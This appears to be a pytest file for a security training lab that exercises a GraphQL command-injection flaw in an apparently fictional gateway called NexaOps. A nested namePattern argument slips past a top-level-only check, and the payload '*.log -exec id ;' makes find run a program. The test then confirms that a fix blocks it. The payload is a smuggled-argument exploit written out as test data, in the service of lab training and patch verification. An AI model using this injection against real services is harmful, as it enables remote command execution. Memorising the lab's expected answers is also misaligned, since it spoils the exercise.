"""Lab 36 graphql-host-logfiles-nested-args, end to end through the NexaOps port (the gateway) with the API key from
My account: NexaOps' argument check reads top-level arguments only, so the nested logFiles(namePattern) reaches
find as several arguments and -exec runs a program.
"""
from __future__ import annotations

from conftest import secure_then_restore

LAB = "graphql-host-logfiles-nested-args"
PAYLOAD = "*.log -exec id ;"
ARGUMENT_MESSAGE = ("Argument check failed: values for host and log file lookups may not start with '-' or "
                    "contain whitespace.")


def log_files(api, pattern, host="web-01"):
    return api.graphql("query($h: String!, $p: String) { host(name: $h) { logFiles(namePattern: $p) } }",
                       {"h": host, "p": pattern})


def test_lab36_graphql_host_logfiles_nested_args(api, academy):
    academy.fresh(LAB)

    listed = api.graphql('{ host(name: "web-01") { hostname logFiles } }')
    assert listed.json() == {"data": {"host": {"hostname": "web-01",
                                               "logFiles": ["auth.log", "nginx/access.log", "nginx/error.log"]}}}
    refused = api.graphql('{ host(name: "*.log -exec id ;") { hostname } }')
    assert refused.status_code == 400 and refused.json() == {"errors": [{"message": ARGUMENT_MESSAGE}]}

    either = log_files(api, "syslog -o -name auth.log").json()
    assert either["data"]["host"]["logFiles"] == ["auth.log", "syslog"], either

    exploit = log_files(api, PAYLOAD)
    assert exploit.status_code == 200, exploit.text
    files = exploit.json()["data"]["host"]["logFiles"]
    assert files and all(line.startswith("uid=10001(svc-agent)") for line in files), files
    academy.wait_solved(LAB, 10)

    def replay():
        blocked = log_files(api, PAYLOAD).json()
        assert blocked["data"] == {"host": None}
        assert blocked["errors"][0]["message"] == "namePattern must be one file name pattern such as *.log or nginx-*.gz."

    def still_works():
        assert log_files(api, "access.*").json()["data"]["host"]["logFiles"] == \
            ["nginx/access.log", "nginx/access.log.1"]

    secure_then_restore(academy, LAB, replay, still_works=still_works)
